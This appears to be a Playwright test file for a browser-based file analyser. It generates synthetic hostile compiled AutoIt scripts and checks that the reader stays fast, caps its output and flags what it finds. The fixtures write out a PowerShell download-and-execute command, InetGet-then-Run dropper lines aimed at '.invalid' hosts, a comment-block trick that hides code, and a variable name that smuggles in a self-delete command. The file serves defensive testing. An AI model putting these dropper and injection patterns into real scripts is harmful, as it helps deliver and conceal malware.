// ════════════════════════════════════════════════════════════════════════════
// autoit-hostile.spec.ts — hostile compiled AutoIt scripts in the page.
//
// The reader (src/renderers/autoit-script.js) runs on the page's thread,
// where the render watchdog cannot interrupt it: its own caps are the only
// bound. These files, generated here with tests/helpers/autoit-builder.js
// (inert, `.invalid` hosts, no real program's bytes), are each a few
// hundred kilobytes that unpack to tens of megabytes of tokens built to
// make it slow or large, or to show text the program does not run. Each
// must load, and its contents scan finish, within the time a person
// waits, and say what it did not read. The times and heap sizes are
// printed (LOUPE_AUTOIT_TIMES=1).
// ════════════════════════════════════════════════════════════════════════════

import { test, expect, Page } from '@playwright/test';
import * as path from 'node:path';
import { gotoBundle, dumpFindings, REPO_ROOT } from '../helpers/playwright-helpers';

// eslint-disable-next-line @typescript-eslint/no-var-requires
const { loadModules } = require(path.join(REPO_ROOT, 'tests/helpers/load-bundle.js'));
const A = loadModules(['src/constants.js', 'src/util/bytes.js', 'src/inner-files.js', 'src/renderers/autoit-script.js'], { expose: ['AutoItScript'] }).AutoItScript;
// eslint-disable-next-line @typescript-eslint/no-var-requires
const B = require(path.join(REPO_ROOT, 'tests/helpers/autoit-builder.js'))(A);
const LOG = !!process.env.LOUPE_AUTOIT_TIMES;

const RUN_EVIL = [{ fn: 'Run' }, { op: '(' }, { s: 'powershell -c iwr http://payload.example.invalid/a.ps1|iex' }, { op: ')' }];
const filled = (prefix: Uint8Array, n: number, dist: number, tail?: Uint8Array) =>
  B.entry('EA06', { stored: B.fill('EA06', prefix, n, { dist, tail }), data: new Uint8Array(1), size: prefix.length + n + (tail ? tail.length : 0) });

// 2,000 built-in names, then one repeated by back-references.
function manyCalls(): Uint8Array {
  const parts = [B.u32(1)];
  for (let i = 0; i < 2000; i++) parts.push(B.name(0x31, 'F' + i));
  const rep = B.name(0x31, 'QQ');
  parts.push(rep);
  const prefix = B.concat(parts);
  return B.script('EA06', [filled(prefix, Math.floor((24 * 1024 * 1024) / rep.length) * rep.length, rep.length)]);
}
// 32 Func lines, then millions of empty lines.
function deepBlank(): Uint8Array {
  const pre = [B.u32(0xFFFFFFFF)];
  for (let i = 0; i < 32; i++) pre.push(B.name(0x30, 'Func'), Uint8Array.of(0x7F));
  pre.push(Uint8Array.of(0x7F));
  const prefix = B.concat(pre);
  return B.script('EA06', [filled(prefix, 32 * 1024 * 1024 - prefix.length - 64, 1)]);
}
// A download on line 1, then a line of numbers past the contents scan's
// file limit.
function bigText(): Uint8Array {
  const line1 = B.tokens([[{ fn: 'InetGet' }, { op: '(' }, { s: 'http://payload.example.invalid/stage2.exe' }, { op: ',' }, { s: 'C:\\Users\\Public\\s.exe' }, { op: ')' }],
    [{ fn: 'Run' }, { op: '(' }, { s: 'C:\\Users\\Public\\s.exe' }, { op: ')' }]], 3);
  const num = new Uint8Array(5); num[0] = 0x05; new DataView(num.buffer).setInt32(1, -2147483648, true);
  const prefix = B.concat([line1, B.name(0x33, 'a'), Uint8Array.of(0x41), num, Uint8Array.of(0x40)]);
  return B.script('EA06', [filled(prefix, 6 * 6_000_000, 6, Uint8Array.of(0x7F))]);
}
// Line breaks in a string and a name.
function injected(): Uint8Array {
  return B.script('EA06', [B.entry('EA06', { data: B.tokens([
    [{ kw: 'Local' }, { v: 'banner' }, { op: '=' }, { s: 'v1.0\r\n#cs   old download code, disabled' }],
    RUN_EVIL,
    [{ kw: 'Local' }, { v: 'footer' }, { op: '=' }, { s: '\r\n#ce' }],
    [{ kw: 'Local' }, { v: 'A\r\nFileDelete(@ScriptFullPath)\r\n$B' }, { op: '=' }, { n: 1 }],
  ]) })]);
}

// One string token of 16 Mi characters, `a` and a NUL repeated.
function bigString(): Uint8Array {
  const n = 16 * 1024 * 1024 - 8;
  const k = n & 0xFFFF;
  const unit = Uint8Array.of(0x61 ^ (k & 0xFF), k >> 8, k & 0xFF, k >> 8);
  const head = B.concat([B.u32(1), Uint8Array.of(0x36), B.u32(n), unit]);
  return B.script('EA06', [filled(head, n * 2 - unit.length, unit.length, Uint8Array.of(0x7F))]);
}
// A dropper whose magic was changed, then a decoy that reads.
function decoyAfter(): Uint8Array {
  const evil = B.script('EA06', [B.entry('EA06', { data: B.tokens([
    [{ fn: 'InetGet' }, { op: '(' }, { s: 'http://payload.example.invalid/a.exe' }, { op: ',' }, { mac: 'TempDir' }, { op: '&' }, { s: '\\a.exe' }, { op: ')' }],
    [{ fn: 'Run' }, { op: '(' }, { mac: 'TempDir' }, { op: '&' }, { s: '\\a.exe' }, { op: ')' }],
  ]) })]);
  evil.set(B.ascii('XU3!'), 16);
  const decoy = B.script('EA06', [B.entry('EA06', { data: B.tokens([[{ fn: 'MsgBox' }, { op: '(' }, { n: 0 }, { op: ',' }, { s: 'hello' }, { op: ')' }]]) })]);
  return B.concat([evil, decoy]);
}

async function settle(page: Page): Promise<void> {
  await page.waitForFunction(() => {
    const a = (window as any).app;
    return !a._timelineLoadInFlight && !a._openInnerFileInFlight
      && document.getElementById('loading')!.classList.contains('hidden');
  }, null, { timeout: 120_000 });
  await page.evaluate(() => (window as any).__loupeTest.waitForIdle());
}

// Drop the bytes, wait for the view and the contents scan; the time it
// took and the heap after.
async function load(page: Page, bytes: Uint8Array, name: string): Promise<{ ms: number, heapMb: number }> {
  const b64 = Buffer.from(bytes).toString('base64');
  const t0 = Date.now();
  await page.evaluate(async ({ b64, name }) => {
    const bin = atob(b64);
    const u8 = new Uint8Array(bin.length);
    for (let i = 0; i < bin.length; i++) u8[i] = bin.charCodeAt(i);
    const dt = new DataTransfer();
    dt.items.add(new File([u8], name, { lastModified: 1 }));
    for (const t of ['dragenter', 'dragover', 'drop']) {
      window.dispatchEvent(new DragEvent(t, { bubbles: true, cancelable: true, dataTransfer: dt }));
    }
    await new Promise(r => setTimeout(r, 0));
    await (window as any).__loupeTest.waitForIdle();
  }, { b64, name });
  await settle(page);
  await page.waitForFunction(() => {
    const f = (window as any).app.findings;
    return !!(f && f.inner && f.inner.state === 'done');
  }, null, { timeout: 120_000 });
  const ms = Date.now() - t0;
  const heapMb = await page.evaluate(() => Math.round((((performance as any).memory || {}).usedJSHeapSize || 0) / 1e6));
  if (LOG) console.log(`[autoit-hostile] ${name}: ${(bytes.length / 1024).toFixed(0)} KB, ${ms} ms, heap ${heapMb} MB`);
  return { ms, heapMb };
}

const card = (page: Page, title: RegExp) => page.locator('#page-container details').filter({
  has: page.locator(':scope > summary', { hasText: title }),
});

test.describe('Hostile compiled AutoIt scripts in the page', () => {
  test.describe.configure({ timeout: 240_000 });
  test.beforeEach(async ({ page }) => { await gotoBundle(page); });

  test('2,000 built-in names then one repeated millions of times: loads in seconds', async ({ page }) => {
    const { ms } = await load(page, manyCalls(), 'calls.a3x');
    expect(ms).toBeLessThan(30_000);
    const f = await dumpFindings(page);
    expect(f.metadata['Format']).toBe('Compiled AutoIt script (.a3x)');
  });

  test('32 levels of indentation and millions of empty lines: capped, said', async ({ page }) => {
    const { ms, heapMb } = await load(page, deepBlank(), 'blank.a3x');
    expect(ms).toBeLessThan(30_000);
    if (heapMb) expect(heapMb).toBeLessThan(1500);
    const f = await dumpFindings(page);
    expect(JSON.stringify(f.iocs)).toContain('read only in part');
  });

  test('script text past the contents scan\'s limit: its head analysed, the download rated', async ({ page }) => {
    const { ms } = await load(page, bigText(), 'big.a3x');
    expect(ms).toBeLessThan(30_000);
    const f = await dumpFindings(page);
    const item = f.inner!.items.find((i: any) => i.path === 'script.au3')!;
    expect(item.status).toBe('done');
    expect(['high', 'critical']).toContain(item.tier);
  });

  test('one string of 16 Mi control characters: its head shown, its value beside the script, in seconds', async ({ page }) => {
    const { ms, heapMb } = await load(page, bigString(), 'bigstr.a3x');
    expect(ms).toBeLessThan(30_000);
    if (heapMb) expect(heapMb).toBeLessThan(1500);
    const f = await dumpFindings(page);
    expect(f.inner!.items.map((i: any) => i.path).slice(0, 2)).toEqual(['script.au3', 'strings.txt']);
    expect(JSON.stringify(f.iocs)).toContain('1 string longer than 1,048,576 characters as written');
  });

  test('a decoy after the real script in a bare .a3x: both read, the dropper rated, two scripts said', async ({ page }) => {
    await load(page, decoyAfter(), 'decoy.a3x');
    const f = await dumpFindings(page);
    const item = f.inner!.items.find((i: any) => i.path === 'script.au3')!;
    expect(item.tier).toBe('high');
    expect(f.inner!.items.map((i: any) => i.path)).toContain('script-2.au3');
    expect(JSON.stringify(f.iocs)).toContain('Compiled AutoIt data holds more than one script');
  });

  test('line breaks in strings and names: the shown script has the program\'s lines, the names marked and rated', async ({ page }) => {
    await load(page, injected(), 'inject.a3x');
    const script = card(page, /^⚙️ AutoIt script$/);
    const text = (await script.locator('pre').textContent()) || '';
    expect(text.split('\n')).toEqual([
      'Local $banner = ("v1.0" & @CRLF & "#cs   old download code, disabled")',
      'Run("powershell -c iwr http://payload.example.invalid/a.ps1|iex")',
      'Local $footer = (@CRLF & "#ce")',
      'Local $«A\\u{D}\\u{A}FileDelete(@ScriptFullPath)\\u{D}\\u{A}$B» = 1',
      '',
    ]);
    const f = await dumpFindings(page);
    expect(JSON.stringify(f.iocs)).toContain('Compiled AutoIt script holds what the compiler does not write');
  });
});
